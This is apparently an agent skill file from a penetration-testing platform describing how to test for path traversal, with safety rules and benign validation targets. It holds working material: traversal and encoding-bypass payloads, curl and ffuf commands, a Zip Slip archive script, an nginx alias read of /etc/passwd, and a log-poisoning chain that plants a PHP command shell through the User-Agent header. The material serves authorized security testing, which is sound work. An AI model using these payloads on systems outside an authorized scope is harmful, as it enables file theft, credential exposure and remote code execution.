---
skill_id: skill.family.path_traversal
name: Path Traversal
version: 1.1.0
category: vulnerability_testing
family_id: path_traversal
phase_ids:
- P04
- P12
- P15
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-lfi
optional_tools:
- ffuf-files
- wapiti
- dirsearch
fallback_tools:
- ffuf-files
- wapiti
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.path_traversal
aliases:
- path traversal
- directory traversal
- ../
- dot dot slash
- file read
- zip slip
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica path_traversal (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Path Traversal — Leitura de arquivo fora do diretório esperado via sequência ../ ou encoding equivalente.

Família canônica `path_traversal` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.path_traversal`.

# When To Use

- Fase(s) primária(s): P15
- Fases relacionadas: P04, P12, P15
- Gatilhos/aliases: path traversal, directory traversal, ../, dot dot slash, file read, zip slip

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-lfi`

# Execution Strategy

1. parâmetros de download/preview/relatório são os pontos típicos
2. zip slip: upload de archive com paths ../ (somente lab/autorizado)

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-lfi | templates de traversal | stage 1 |

# Payload Candidates

- `../`
- `..\`
- `%2e%2e%2f`
- `..;/`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: arquivo fora do webroot lido com amostra redigida
- weak: erro de path sem leitura

Política de evidência: path_traversal: exigir conteúdo lido; erro = candidate

# Validation Logic

- **Sinal de confirmação**: Leitura de arquivo fora do diretório esperado via sequência ../ ou encoding equivalente.
- **Método seguro**: Confirmar com arquivo de teste conhecido — sem varredura de arquivos sensíveis.
- **Ferramentas de confirmação**: `nuclei-lfi`, `ffuf-files`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.path_traversal": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "path_traversal"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.path_traversal) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.path_traversal — Path Traversal and File Inclusion Risk Validation

> Fonte: `skills/vulnerability_testing/path_traversal.md` (superseded_by skill.family.path_traversal)

### Objective

Validate file path traversal or Local File Inclusion (LFI) risk using benign target files and response comparison. Path traversal allows reading files outside the application's intended directory — often leading to source code, configuration files, and credentials. Validation uses safe benign targets (e.g., `/etc/hostname`, `/etc/timezone`) to confirm the traversal works without collecting sensitive data.

### When To Use

Use when parameters such as `file`, `path`, `template`, `theme`, `download`, `attachment`, `image`, `locale`, `lang`, `page`, `include`, `dir`, `folder`, `doc`, or `filename` appear in reports or discovered endpoints.

Also check:
- File download endpoints (`/download?id=`, `/get?file=`, `/export?format=`)
- Image serving (`/image?src=`, `/avatar?path=`)
- Template/theme selectors (`?theme=default`, `?locale=en`)
- Archive extraction (ZIP, TAR) that might allow Zip Slip

### Preconditions

- Endpoint and file parameter are in scope.
- Benign target files are used for validation (prefer OS files like `/etc/hostname` or `/etc/timezone` over sensitive files).
- Sensitive file retrieval is not attempted without explicit authorization.
- Do not attempt to read `/etc/passwd`, `/etc/shadow`, private keys, or application config files for validation — use benign markers only.

### Offensive Reasoning

- O que essa descoberta pode permitir? Reading unintended files from the server filesystem.
- Isso pode gerar pivo? Yes, exposed configs can lead to credentials, DB connection strings, API keys, SSH keys.
- Isso pode expor credenciais? Yes, but collection is restricted to benign validation targets only.
- Isso pode aumentar superficie? Yes, it reveals filesystem trust boundaries.
- Isso pode virar attack path? Yes, traversal → config file → DB credentials → lateral movement.

Common HackerOne patterns:
- **Download endpoint**: `/download?file=invoice.pdf` → `/download?file=../../../etc/hostname`
- **Template selector**: `?theme=default` → `?theme=../../../etc/hostname`
- **Language/locale**: `?lang=en` → `?lang=../../../etc/hostname` (some apps include `lang.php`)
- **Image serving**: `?img=photo.jpg` → `?img=../../../etc/hostname`
- **Zip Slip**: Archive uploaded with entries like `../../../../.ssh/authorized_keys` — overwrite files on extraction
- **Log poisoning + LFI**: Access `/var/log/apache2/access.log` after injecting PHP payload in User-Agent

### Execution Strategy

**HOW to establish baseline:**
```bash
### Step 1: Identify the file parameter and normal behavior
curl -s "https://target.com/download?file=readme.txt" \
  -H "Authorization: Bearer TOKEN" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n" \
  -o /tmp/baseline_response.txt

### Record: status code, body size, content-type header
BASELINE_SIZE=$(curl -s "https://target.com/download?file=readme.txt" -w "%{size_download}" -o /dev/null)
echo "Baseline size: $BASELINE_SIZE bytes"

### Step 2: Test invalid file to establish "not found" response
curl -s "https://target.com/download?file=NONEXISTENT_FILE_1337.txt" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n" \
  -o /tmp/notfound_response.txt
### Record the "not found" size for comparison
```

**HOW to test traversal payloads:**
```bash
### The benign traversal target: /etc/hostname (usually just the server hostname — 5-30 bytes, not sensitive)
### We compare the response to "not found" — a DIFFERENT response = traversal works

### Test raw ../
curl -s "https://target.com/download?file=../../../etc/hostname" \
  -H "Authorization: Bearer TOKEN" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n"
### If size differs from "not found" AND contains short hostname string: TRAVERSAL CONFIRMED

### Test URL-encoded ..%2f
curl -s "https://target.com/download?file=..%2f..%2f..%2fetc%2fhostname" \
  -H "Authorization: Bearer TOKEN" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n"

### Test double URL-encoded %252e%252e%252f  
curl -s "https://target.com/download?file=%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fhostname" \
  -H "Authorization: Bearer TOKEN" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n"

### Test ..%252f (mixed encoding)
curl -s "https://target.com/download?file=..%252f..%252f..%252fetc%252fhostname" \
  -H "Authorization: Bearer TOKEN" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n"

### Test with null byte (legacy PHP)
curl -s "https://target.com/download?file=../../../etc/hostname%00.jpg" \
  -H "Authorization: Bearer TOKEN" \
  -w "\nSTATUS: %{http_code} SIZE: %{size_download}\n"
```

**HOW to use ffuf for rapid payload testing:**
```bash
### Create a wordlist of traversal variants
cat > /tmp/traversal_payloads.txt << 'EOF'
../../../etc/hostname
..%2f..%2f..%2fetc%2fhostname
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fhostname
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fhostname
..%252f..%252f..%252fetc%252fhostname
....//....//....//etc/hostname
..\/..\/..\/etc\/hostname
EOF

### Run ffuf filtering out the "not found" response size
NOT_FOUND_SIZE=$(curl -s "https://target.com/download?file=NOMATCH" -w "%{size_download}" -o /dev/null)

ffuf -u "https://target.com/download?file=FUZZ" \
  -w /tmp/traversal_payloads.txt \
  -H "Authorization: Bearer TOKEN" \
  -fs "$NOT_FOUND_SIZE" \
  -mc all \
  -o /tmp/traversal_results.json

### Any hit that doesn't match the "not found" size = traversal candidate
```

**HOW to confirm the traversal works (vs false positive):**
```bash
### After finding a responsive payload, confirm the content is actually a file (not just a size difference)
### Use /etc/timezone (small, non-sensitive, predictable content like "UTC" or "America/New_York")
curl -s "https://target.com/download?file=../../../etc/timezone"
### Expected if traversal works: "UTC\n" or "America/New_York\n"
### This is non-sensitive but CONFIRMS the traversal is real

### Alternative safe target: /proc/version (shows kernel version — non-sensitive, distinctive)
curl -s "https://target.com/download?file=../../../proc/version"
### If "Linux version 5.x..." appears: CONFIRMED LFI

### STOP HERE — do not proceed to read /etc/passwd, config files, or credentials
### Create human review item for escalation
```

**HOW to test for Windows path traversal (if target is Windows):**
```bash
### Windows targets use backslash or drive letter traversal
curl -s "https://target.com/download?file=..%5c..%5c..%5cWindows%5cwin.ini"
curl -s "https://target.com/download?file=..\..\..\Windows\win.ini"
curl -s "https://target.com/download?file=C:\Windows\win.ini"
### win.ini contains "[fonts]" header — non-sensitive, confirms Windows traversal
```

**Negative control:**
```bash
### Test that a NORMAL filename works (baseline)
curl -s "https://target.com/download?file=readme.txt" -w "STATUS: %{http_code}\n"

### Test that a clearly invalid traversal syntax is rejected
curl -s "https://target.com/download?file=....../etc/hostname" -w "STATUS: %{http_code}\n"
### Generic error = WAF/filter caught it (expected) — compare to the working payload
```

### Tool Mapping

- curl: controlled path payload request and response comparison.
- ffuf: rapid traversal payload wordlist testing with size-based filtering.
- nuclei: optional template-based LFI validation.
- manual_http_probe: fallback for authenticated file flows.

### Payload Candidates

Safe benign traversal targets:
```
/etc/hostname          (server hostname — ~20 bytes, unique, non-sensitive)
/etc/timezone          (timezone string like "UTC" — non-sensitive)
/proc/version          (kernel version — non-sensitive but distinctive)
C:\Windows\win.ini     (Windows: [fonts] header — non-sensitive)
```

Traversal encoding variants:
```
../../../              raw
..%2f..%2f..%2f        URL-encoded slash
%2e%2e%2f%2e%2e%2f     URL-encoded dots and slash
%252e%252e%252f        double URL-encoded
..%252f..%252f         mixed encoding
....//....//           filter bypass (double-dot filter evasion)
..\/..\/               backslash mixed
../../../%00.jpg       null byte (legacy PHP extension strip)
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Expected evidence must include baseline response, traversal response, payload, and benign target rationale.

### Expected Evidence

For each traversal test:

- `baseline_request_response`: normal file request — status code and response size for the expected file.
- `notfound_response_size`: response when an invalid filename is requested — the "not found" baseline for comparison.
- `traversal_payload_used`: exact encoded payload string (`../../../etc/hostname` or `..%2f..%2f..%2fetc%2fhostname`).
- `traversal_response`: status code, response size, and first 100 bytes of response body — shows if benign file content appeared.
- `negative_control`: invalid traversal syntax that should fail — confirms filter is present but bypassable.
- `sensitive_file_access_blocked`: explicit statement that no sensitive files (/etc/passwd, config files, keys) were read.

**HOW to confirm traversal (not false positive):**
- Response size differs from "not found" baseline → different content was served.
- Response body contains recognizable benign file content (`UTC`, server hostname, `[fonts]`).
- NOT a confirmation: just a 200 status code (could be custom 200 error page).
- NOT a confirmation: any size difference (could be error message with the path reflected).

### Validation Logic

**HOW to validate — step by step:**

1. **Establish baseline**: request a valid file and an invalid file — record both sizes.
2. **Send traversal payload**: use safe target (`/etc/hostname` or `/etc/timezone`).
3. **Compare sizes**: traversal response size should differ from "not found" AND should be small (hostname is ~20 bytes).
4. **Confirm content**: first 100 bytes — does it look like the benign file? (`UTC\n`, hostname string, `[fonts]`).
5. **Run negative control**: non-traversal invalid path returns "not found" size.
6. **STOP** — document finding, do NOT read sensitive files.

Status decisions:
- `validated`: Traversal payload returns content that matches the benign target file (size + content confirms it), distinct from "not found" response, AND negative control returns expected error.
- `partial`: Response size differs from "not found" but content is ambiguous (could be path reflection in error message, not file content).
- `inconclusive`: All traversal variants return same response as "not found" — application normalizes or rejects paths.
- `blocked`: Sensitive file access required to confirm — human review needed; WAF blocks automated traversal probing.

### Retry Strategy

Try alternative syntax families. If `../` fails:
- Try `..%2f` (URL-encoded slash)
- Try `%2e%2e%2f` (URL-encoded dots)
- Try `%252e%252e%252f` (double URL-encoded)
- Try `....//` (double-dot filter bypass)
- Try adding file extensions: `../../../etc/hostname.jpg` (some apps require specific extensions)
- Try absolute path: `/etc/hostname` (some apps accept absolute paths directly)

If HTTP path fails, try POST body parameters, JSON body, XML body, and multipart form data.

#### reddelexc Techniques (2.1.0)

##### Zip Slip — Archive Extraction Path Traversal
When an app extracts ZIP/TAR/JAR archives without validating entry paths:
```python
### Malicious zip entry: ../../../../etc/cron.d/backdoor
import zipfile, io
buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w') as zf:
    zf.writestr('../../../../tmp/pwned.txt', 'zip_slip_confirmed')
buf.seek(0)
### Upload buf.getvalue() as a ZIP file to the target's archive upload endpoint
```
Confirm by checking if the sentinel file appears at the traversed path (OOB or via error response).

##### Nginx Alias Misconfiguration
When nginx is configured as `alias /static/` → `location /files` maps to `/files/` but `location /files` (no trailing slash) allows traversal:
```bash
### If Location: /files (no trailing slash), try:
curl 'https://target.com/files../etc/passwd'
### Nginx resolves /static/../etc/passwd → /etc/passwd
```
Look for: nginx static file serving, `/assets`, `/static`, `/uploads` paths.

##### Auth Cookie + Path Traversal → Source Code (Starbucks)
Some apps use path components to determine tenant/org context. If the auth cookie or session embeds a path:
```
Cookie: session=../admin
GET /dashboard → server reads /var/app/admin/dashboard → wrong tenant's data
```

##### Path Traversal → Log Poisoning → RCE
```bash
### Step 1: Confirm traversal to Apache access log
curl 'https://target.com/download?file=../../../var/log/apache2/access.log'
### Step 2: Poison log by sending PHP as User-Agent
curl -A '<?php system($_GET["cmd"]); ?>' https://target.com/
### Step 3: Execute via traversal
curl 'https://target.com/download?file=../../../var/log/apache2/access.log&cmd=id'
```
Human review required before step 2.

### Chaining Opportunities

- Traversal confirmed → `/etc/passwd` for user enumeration (human review).
- Traversal → application config file → DB credentials → SQL direct access.
- Traversal → AWS credentials file (`~/.aws/credentials`) → cloud resource access.
- Traversal → source code → hardcoded API keys/secrets.
- Traversal → LFI to RCE via log poisoning (User-Agent injection + `/var/log/apache2/access.log`).

### False Positive Controls

- Include a valid baseline and "not found" baseline as size references.
- Confirm the response body actually contains recognizable file content — not just path reflection.
- Check if `200` responses contain WAF block pages with the path included (common false positive source).
- Redact accidental sensitive content in evidence.

### Post-Execution Updates

Update memory with parameter, payload family, affected path and review flags for sensitive exposure.

#### Changelog

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: zip slip pattern with Python code, nginx alias misconfiguration, auth cookie path traversal, log poisoning chain from reddelexc.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Safe benign traversal targets (/etc/hostname, /etc/timezone), encoding variant catalog, ffuf size-based filtering methodology, Windows path traversal, confirmation methodology vs false positive controls, null byte and double-encoding bypasses.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: gist-risk-coverage-2026-05-20
- Change type: initial_skill
- Added learning: HackerOne manifest includes file leak and path traversal patterns needing safe validation.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
